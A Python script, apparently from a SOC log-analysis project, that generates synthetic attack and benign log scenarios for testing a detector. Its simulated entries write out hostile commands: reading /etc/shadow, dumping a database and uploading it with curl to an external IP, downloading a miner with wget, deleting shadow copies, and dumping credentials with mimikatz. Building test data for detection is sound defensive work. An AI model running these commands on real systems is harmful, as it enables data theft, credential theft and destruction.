"""Генератор тестових сценаріїв логів для Pu1se.

Створює data/test/*.log — різні сценарії атак і «чисті» дні, щоб перевірити аналізатор.
Формат той самий, що в data/demo_logs.log (WinEventLog / syslog / Firewall / WAF / IDS / EDR / VPN / JSON).

Запуск: python scripts/generate_test_logs.py
"""
import json
import random
from datetime import datetime, timedelta
from pathlib import Path

OUT = Path(__file__).resolve().parent.parent / "data" / "test"

HOSTS = {
    "DC-02": "10.10.0.10", "FILE-SRV-01": "10.10.0.21", "SQL-02": "10.10.0.31", "TS-01": "10.10.1.8",
    "JUMP-02": "10.10.1.16", "WS-ACC-04": "10.10.2.14", "WS-MKT-09": "10.10.2.29", "WS-DEV-02": "10.10.2.52",
    "WS-HR-12": "10.10.2.61",
}
WORKSTATIONS = ["WS-ACC-04", "WS-MKT-09", "WS-DEV-02", "WS-HR-12"]
LINUX = {"bastion-02": "10.10.3.5", "web-02": "10.10.3.11", "gitlab-01": "10.10.3.40"}
USERS = ["o.hrytsenko", "n.lysenko", "v.tkachenko", "s.moroz", "k.savchuk", "r.vovk", "l.ivanova"]
BOT_IPS = ["45.95.147.22", "193.142.146.35", "92.63.197.61", "141.98.11.70", "179.43.180.108", "198.235.24.9"]
SCANNER_IP = "10.0.9.9"


def iso(dt):
    return dt.strftime("%Y-%m-%dT%H:%M:%SZ")


def sys_ts(dt):
    return dt.strftime("%b %d %H:%M:%S")


class Log:
    def __init__(self, start, seed):
        self.start = start
        self.rnd = random.Random(seed)
        self.items = []

    def t(self, a_h=0.0, b_h=8.0):
        return self.start + timedelta(seconds=self.rnd.randint(int(a_h * 3600), int(b_h * 3600)))

    def win(self, dt, host, eid, **kw):
        f = " ".join(f'{k}="{v}"' if " " in str(v) else f"{k}={v}" for k, v in kw.items())
        self.items.append((dt, f"{iso(dt)} WinEventLog host={host} HostIp={HOSTS.get(host, '-')} EventID={eid} {f}"))

    def raw(self, dt, line):
        self.items.append((dt, line))

    def ssh(self, dt, host, msg):
        self.raw(dt, f"{sys_ts(dt)} {host} sshd[{self.rnd.randint(1000, 30000)}]: {msg}")

    def write(self, name):
        OUT.mkdir(parents=True, exist_ok=True)
        lines = [l for _, l in sorted(self.items, key=lambda x: x[0])]
        (OUT / name).write_text("\n".join(lines) + "\n", encoding="utf-8")
        print(f"{name}: {len(lines)} рядків")

    # ---------- типовий фон SOC ----------
    def noise(self, scale=1.0, hours=8.0):
        r, n = self.rnd, lambda x: int(x * scale)
        for _ in range(n(200)):
            dt, u, h = self.t(0, hours), r.choice(USERS), r.choice(WORKSTATIONS + ["FILE-SRV-01", "SQL-02"])
            lt = r.choice([2, 3, 3, 11])
            src = HOSTS[r.choice(WORKSTATIONS)] if lt == 3 else "127.0.0.1"
            self.win(dt, h, 4624, LogonType=lt, TargetUser=u, SourceIp=src, Process="User32")
            self.win(dt + timedelta(minutes=r.randint(5, 120)), h, 4634, LogonType=lt, TargetUser=u)
        for _ in range(n(35)):
            dt, u, h = self.t(0, hours), r.choice(USERS), r.choice(WORKSTATIONS)
            self.win(dt, h, 4625, LogonType=2, TargetUser=u, SourceIp="127.0.0.1", Status="0xC000006A")
            self.win(dt + timedelta(seconds=15), h, 4624, LogonType=2, TargetUser=u, SourceIp="127.0.0.1", Process="User32")
        for i in range(int(hours) + 1):
            dt = self.start + timedelta(hours=i, minutes=10)
            self.win(dt, "FILE-SRV-01", 4624, LogonType=5, TargetUser="svc_backup", SourceIp="-", Process="Advapi")
            self.win(dt, "FILE-SRV-01", 4672, SubjectUser="svc_backup", Privileges="SeBackupPrivilege,SeRestorePrivilege")
        for _ in range(max(1, n(3))):
            dt = self.t(0, hours)
            self.win(dt, "DC-02", 4624, LogonType=10, TargetUser="adm.hrytsenko", SourceIp=HOSTS["WS-ACC-04"], Process="User32")
            self.win(dt, "DC-02", 4672, SubjectUser="adm.hrytsenko", Privileges="SeDebugPrivilege,SeTakeOwnershipPrivilege")
        for _ in range(n(140)):
            dt, h, pid, k = self.t(0, hours), r.choice(list(LINUX)), r.randint(1000, 30000), r.random()
            if k < 0.4:
                self.raw(dt, f"{sys_ts(dt)} {h} CRON[{pid}]: (root) CMD (/usr/local/bin/backup-db.sh)")
            elif k < 0.7:
                self.raw(dt, f"{sys_ts(dt)} {h} systemd[1]: Started Session {r.randint(100, 999)} of user deploy.")
            else:
                self.ssh(dt, h, f"Accepted publickey for deploy from 10.10.3.5 port {r.randint(40000, 60000)} ssh2")
        for ip in BOT_IPS[:4]:
            base = self.t(0, hours - 0.5)
            for k in range(r.randint(5, 9)):
                u = r.choice(["root", "admin", "test", "postgres", "ubuntu"])
                who = "root" if u == "root" else f"invalid user {u}"
                self.ssh(base + timedelta(seconds=k * r.randint(3, 9)), "web-02", f"Failed password for {who} from {ip} port {r.randint(30000, 60000)} ssh2")
        for _ in range(n(150)):
            dt = self.t(0, hours)
            self.raw(dt, f"{iso(dt)} Firewall host=fw-edge-02 action=DENY src={r.choice(BOT_IPS)} dst=203.0.113.20 dport={r.choice([22, 23, 445, 3389, 5900])} proto=tcp")
        for _ in range(n(50)):
            dt = self.t(1, 1.5)
            self.raw(dt, f'{iso(dt)} IDS host=ids-02 alert="Port scan detected" severity=medium src={SCANNER_IP} dst={r.choice(list(HOSTS.values()))}')
        for _ in range(n(60)):
            dt = self.t(0, hours)
            rule = r.choice(["SQLi attempt", "XSS attempt", "Path traversal", "Log4Shell probe"])
            self.raw(dt, f'{iso(dt)} WAF host=waf-02 action=BLOCK rule="{rule}" src={r.choice(BOT_IPS)} uri=/api/login')
        base = self.t(2, 3)
        for k in range(n(25)):
            dt = base + timedelta(minutes=k * 3)
            self.raw(dt, f'{iso(dt)} EDR host=WS-MKT-09 alert="Adware detected: BrowserToolbar" action=quarantined severity=low file=C:\\Users\\n.lysenko\\AppData\\toolbar.exe')
        for _ in range(n(40)):
            dt = self.t(0, hours)
            self.raw(dt, f"{iso(dt)} VPN host=vpn-gw-02 event=connect user={r.choice(USERS)} src=93.{r.randint(1, 254)}.{r.randint(1, 254)}.{r.randint(1, 254)} result=success")

    # ---------- будівельні блоки атак ----------
    def rdp_brute(self, t0, host, ip, user, fails=60, step=6):
        for k in range(fails):
            self.win(t0 + timedelta(seconds=k * step), host, 4625, LogonType=10,
                     TargetUser=self.rnd.choice(["administrator", "admin", user, "scanner", user]), SourceIp=ip, Status="0xC000006A")
        t1 = t0 + timedelta(seconds=fails * step + 15)
        self.win(t1, host, 4624, LogonType=10, TargetUser=user, SourceIp=ip, Process="User32")
        return t1

    def psexec_spread(self, t, src_host, user, targets):
        self.win(t, src_host, 4688, SubjectUser=user, NewProcess="C:\\Temp\\PsExec64.exe", CommandLine=f"PsExec64.exe \\\\{targets[0]} -s cmd.exe")
        for i, h in enumerate(targets):
            dt = t + timedelta(minutes=i * 3, seconds=5)
            self.win(dt, h, 4624, LogonType=3, TargetUser=user, SourceIp=HOSTS[src_host], Process="NtLmSsp")
            self.win(dt + timedelta(seconds=2), h, 4672, SubjectUser=user, Privileges="SeDebugPrivilege,SeBackupPrivilege")
            self.win(dt + timedelta(seconds=4), h, 7045, ServiceName="PSEXESVC", ImagePath="%SystemRoot%\\PSEXESVC.exe", SubjectUser=user)
        return t + timedelta(minutes=len(targets) * 3)


# 01. Ransomware: RDP brute force -> PsExec по серверах -> видалення тіньових копій -> шифрування
def s01_ransomware():
    L = Log(datetime(2026, 12, 11, 1, 0), 101)
    L.noise()
    ip, user = "5.188.206.14", "k.savchuk"
    t = L.rdp_brute(L.start + timedelta(hours=1, minutes=47), "TS-01", ip, user, fails=72, step=5)
    L.win(t + timedelta(minutes=2), "TS-01", 4672, SubjectUser=user, Privileges="SeDebugPrivilege,SeImpersonatePrivilege")
    t = L.psexec_spread(t + timedelta(minutes=9), "TS-01", user, ["FILE-SRV-01", "SQL-02", "DC-02"])
    for h in ["FILE-SRV-01", "SQL-02"]:
        L.win(t, h, 4688, SubjectUser=user, NewProcess="C:\\Windows\\System32\\vssadmin.exe", CommandLine="vssadmin delete shadows /all /quiet")
        L.win(t + timedelta(seconds=30), h, 4688, SubjectUser=user, NewProcess="C:\\ProgramData\\lock.exe", CommandLine="C:\\ProgramData\\lock.exe --encrypt D:\\")
        for k in range(6):
            L.raw(t + timedelta(minutes=1 + k), f'{iso(t + timedelta(minutes=1 + k))} EDR host={h} alert="Ransomware behavior: mass file encryption" action=detected severity=critical file=C:\\ProgramData\\lock.exe')
        t += timedelta(minutes=2)
    L.write("01_ransomware_rdp.log")


# 02. Витік даних: SSH brute force на Linux bastion -> sudo -> архів БД -> вивантаження назовні
def s02_exfiltration():
    L = Log(datetime(2026, 12, 11, 22, 0), 202)
    L.noise(0.8)
    ip = "103.251.167.20"
    t0 = L.start + timedelta(hours=3, minutes=5)
    for k in range(48):
        u = L.rnd.choice(["root", "admin", "deploy", "ubuntu"])
        who = u if u in ("root", "deploy") else f"invalid user {u}"
        L.ssh(t0 + timedelta(seconds=k * 4), "bastion-02", f"Failed password for {who} from {ip} port {L.rnd.randint(30000, 60000)} ssh2")
    t1 = t0 + timedelta(seconds=48 * 4 + 20)
    L.ssh(t1, "bastion-02", f"Accepted password for deploy from {ip} port 51522 ssh2")
    cmds = ["/usr/bin/cat /etc/shadow", "/usr/bin/pg_dump -h 10.10.0.31 -U postgres crm -f /tmp/.c.sql",
            "/usr/bin/tar czf /tmp/.c.tgz /tmp/.c.sql", f"/usr/bin/curl -T /tmp/.c.tgz http://{ip}:8443/up"]
    for i, c in enumerate(cmds):
        dt = t1 + timedelta(minutes=2 + i * 3)
        L.raw(dt, f"{sys_ts(dt)} bastion-02 sudo:   deploy : TTY=pts/1 ; PWD=/home/deploy ; USER=root ; COMMAND={c}")
    dt = t1 + timedelta(minutes=12)
    L.raw(dt, f"{iso(dt)} Firewall host=fw-edge-02 action=ALLOW src=10.10.3.5 dst={ip} dport=8443 proto=tcp bytes=2147483648")
    L.raw(dt, f'{iso(dt)} IDS host=ids-02 alert="Large outbound transfer to rare external IP" severity=high src=10.10.3.5 dst={ip}')
    L.write("02_data_exfiltration_ssh.log")


# 03. Дві незалежні атаки за одну ніч + невдалий брутфорс ботів
def s03_two_attacks():
    L = Log(datetime(2026, 12, 12, 0, 0), 303)
    L.noise(1.2)
    # A: RDP на JUMP-02 -> Domain Admins -> DC
    ip_a, user_a = "185.156.73.54", "r.vovk"
    t = L.rdp_brute(L.start + timedelta(hours=1, minutes=12), "JUMP-02", ip_a, user_a, fails=40, step=8)
    L.win(t + timedelta(minutes=3), "JUMP-02", 4672, SubjectUser=user_a, Privileges="SeDebugPrivilege")
    L.win(t + timedelta(minutes=4), "JUMP-02", 4688, SubjectUser=user_a, NewProcess="C:\\Windows\\System32\\net.exe", CommandLine=f'net group "Domain Admins" {user_a} /add /domain')
    L.win(t + timedelta(minutes=4, seconds=2), "DC-02", 4728, SubjectUser=user_a, MemberName=user_a, Group="Domain Admins")
    L.psexec_spread(t + timedelta(minutes=10), "JUMP-02", user_a, ["DC-02"])
    # B: SSH на gitlab-01 -> sudo (майнер)
    ip_b = "212.70.149.10"
    t0 = L.start + timedelta(hours=5, minutes=30)
    for k in range(25):
        L.ssh(t0 + timedelta(seconds=k * 10), "gitlab-01", f"Failed password for git from {ip_b} port {L.rnd.randint(30000, 60000)} ssh2")
    t1 = t0 + timedelta(seconds=270)
    L.ssh(t1, "gitlab-01", f"Accepted password for git from {ip_b} port 40122 ssh2")
    for i, c in enumerate(["/usr/bin/wget http://212.70.149.10/xmrig -O /tmp/.x", "/usr/bin/chmod +x /tmp/.x", "/usr/bin/crontab -l"]):
        dt = t1 + timedelta(minutes=1 + i)
        L.raw(dt, f"{sys_ts(dt)} gitlab-01 sudo:   git : TTY=pts/0 ; PWD=/var/opt/gitlab ; USER=root ; COMMAND={c}")
    # C: боти довбуть web-02 (без успіху) — 2 IP по 15+ спроб
    for ip in ["45.95.147.22", "141.98.11.70"]:
        base = L.start + timedelta(hours=L.rnd.randint(2, 6))
        for k in range(18):
            L.ssh(base + timedelta(seconds=k * 5), "web-02", f"Failed password for root from {ip} port {L.rnd.randint(30000, 60000)} ssh2")
    L.write("03_two_attacks_mixed.log")


# 04. Лише невдалі брутфорси (атаки не вдалися) — має бути тільки Low
def s04_failed_brute_only():
    L = Log(datetime(2026, 12, 9, 20, 0), 404)
    L.noise(0.6)
    for host, ips in [("TS-01", ["91.191.209.198", "80.94.95.115"]), ("web-02", ["218.92.0.112", "61.177.172.140", "45.95.147.22"])]:
        for ip in ips:
            base = L.t(0.5, 7)
            for k in range(L.rnd.randint(30, 120)):
                dt = base + timedelta(seconds=k * 3)
                if host.startswith("web"):
                    L.ssh(dt, host, f"Failed password for invalid user {L.rnd.choice(['admin', 'oracle', 'pi', 'test'])} from {ip} port {L.rnd.randint(30000, 60000)} ssh2")
                else:
                    L.win(dt, host, 4625, LogonType=10, TargetUser=L.rnd.choice(["administrator", "admin", "user1"]), SourceIp=ip, Status="0xC000006A")
    L.write("04_failed_bruteforce_only.log")


# 05. Звичайний «гучний» робочий день без атак (перевірка хибних спрацювань)
def s05_benign_busy_day():
    L = Log(datetime(2026, 12, 8, 8, 0), 505)
    L.noise(3.0, hours=10)
    # легальні адмін-дії вдень
    for h in ["FILE-SRV-01", "SQL-02", "DC-02"]:
        dt = L.t(2, 6)
        L.win(dt, h, 4624, LogonType=3, TargetUser="adm.hrytsenko", SourceIp=HOSTS["WS-ACC-04"], Process="Kerberos")
        L.win(dt + timedelta(seconds=2), h, 4672, SubjectUser="adm.hrytsenko", Privileges="SeDebugPrivilege")
    L.win(L.t(3, 4), "DC-02", 4720, SubjectUser="adm.hrytsenko", TargetUser="new.intern")
    L.write("05_benign_busy_day.log")


# 06. Той самий тип атаки, але логи у форматі JSON (експорт з Winlogbeat / SIEM)
def s06_json_export():
    L = Log(datetime(2026, 12, 10, 2, 0), 606)
    r = L.rnd

    def j(dt, host, eid, **kw):
        obj = {"TimeCreated": dt.strftime("%Y-%m-%dT%H:%M:%S.000Z"), "Computer": host, "HostIp": HOSTS.get(host, "-"), "EventID": eid}
        obj.update(kw)
        L.raw(dt, json.dumps(obj, ensure_ascii=False))

    for _ in range(300):
        dt, u, h = L.t(0, 6), r.choice(USERS[:-1]), r.choice(WORKSTATIONS[:-1])
        j(dt, h, 4624, LogonType=r.choice([2, 3, 11]), TargetUserName=u, IpAddress=HOSTS[r.choice(WORKSTATIONS)])
        j(dt + timedelta(minutes=r.randint(5, 60)), h, 4634, TargetUserName=u)
    for i in range(6):
        dt = L.start + timedelta(hours=i, minutes=10)
        j(dt, "FILE-SRV-01", 4672, SubjectUserName="svc_backup", Privileges="SeBackupPrivilege")
    ip, user = "194.165.16.72", "l.ivanova"
    t0 = L.start + timedelta(hours=2, minutes=40)
    for k in range(35):
        j(t0 + timedelta(seconds=k * 7), "WS-HR-12", 4625, LogonType=10, TargetUserName=r.choice([user, "administrator"]), IpAddress=ip)
    t1 = t0 + timedelta(seconds=35 * 7 + 10)
    j(t1, "WS-HR-12", 4624, LogonType=10, TargetUserName=user, IpAddress=ip)
    j(t1 + timedelta(minutes=2), "WS-HR-12", 4672, SubjectUserName=user, Privileges="SeDebugPrivilege")
    j(t1 + timedelta(minutes=3), "WS-HR-12", 4732, SubjectUserName=user, MemberName=user, Group="Administrators")
    for i, h in enumerate(["FILE-SRV-01", "SQL-02"]):
        dt = t1 + timedelta(minutes=8 + i * 2)
        j(dt, h, 4624, LogonType=3, TargetUserName=user, IpAddress=HOSTS["WS-HR-12"])
        j(dt + timedelta(seconds=3), h, 7045, SubjectUserName=user, ServiceName="PSEXESVC", ImagePath="%SystemRoot%\\PSEXESVC.exe")
    L.write("06_json_winlogbeat.jsonl")


# 07. Фішинг -> макрос -> C2 БЕЗ брутфорсу. Показує межу поточного MVP (детекція стартує з brute force)
def s07_phishing_limit():
    L = Log(datetime(2026, 12, 11, 9, 0), 707)
    L.noise(0.7)
    user, h = "s.moroz", "WS-ACC-04"
    t = L.start + timedelta(hours=2, minutes=14)
    L.win(t, h, 4688, SubjectUser=user, NewProcess="C:\\Program Files\\Microsoft Office\\WINWORD.EXE", CommandLine="WINWORD.EXE C:\\Users\\s.moroz\\Downloads\\Invoice_2026-12.docm")
    L.win(t + timedelta(seconds=20), h, 4688, SubjectUser=user, NewProcess="C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", CommandLine="powershell -nop -w hidden -enc SQBFAFgA...")
    dt = t + timedelta(seconds=25)
    L.raw(dt, f'{iso(dt)} EDR host={h} alert="Suspicious Office child process: powershell" action=detected severity=high file=C:\\Users\\s.moroz\\Downloads\\Invoice_2026-12.docm')
    for k in range(5):
        dt = t + timedelta(minutes=1 + k * 5)
        L.raw(dt, f'{iso(dt)} IDS host=ids-02 alert="C2 beacon: Cobalt Strike HTTPS" severity=high src={HOSTS[h]} dst=79.137.202.92')
    L.win(t + timedelta(minutes=9), h, 4688, SubjectUser=user, NewProcess="C:\\Users\\Public\\m.exe", CommandLine='m.exe "sekurlsa::logonpasswords" exit')
    L.write("07_phishing_no_bruteforce.log")


# 08. Крайні випадки: сміттєві рядки, порожні рядки, повільний брутфорс (нижче порогу), 9 спроб (менше 10)
def s08_edge_cases():
    L = Log(datetime(2026, 12, 10, 12, 0), 808)
    L.noise(0.3)
    for i, s in enumerate(["", "   ", "random garbage line without format", "{not valid json", "2026-13-45T99:99:99Z Firewall broken=yes",
                           "Feb 30 10:00:00 host bad: invalid date", '{"TimeCreated": "oops", "EventID": 4625}', "ЛОГ КИРИЛИЦЕЮ БЕЗ ФОРМАТУ"]):
        L.raw(L.start + timedelta(minutes=i), s)
    t = L.start + timedelta(hours=1)
    for k in range(9):  # 9 спроб — нижче порогу 10
        L.win(t + timedelta(seconds=k * 5), "TS-01", 4625, LogonType=10, TargetUser="admin", SourceIp="77.90.185.1", Status="0xC000006A")
    t = L.start + timedelta(hours=2)
    for k in range(15):  # повільний брутфорс: 1 спроба / 2 хв (поза вікном 10 хв)
        L.win(t + timedelta(minutes=k * 2), "TS-01", 4625, LogonType=10, TargetUser="admin", SourceIp="77.90.185.2", Status="0xC000006A")
    L.win(t + timedelta(minutes=31), "TS-01", 4624, LogonType=10, TargetUser="admin", SourceIp="77.90.185.2", Process="User32")
    L.write("08_edge_cases.log")


if __name__ == "__main__":
    for fn in [s01_ransomware, s02_exfiltration, s03_two_attacks, s04_failed_brute_only, s05_benign_busy_day,
               s06_json_export, s07_phishing_limit, s08_edge_cases]:
        fn()
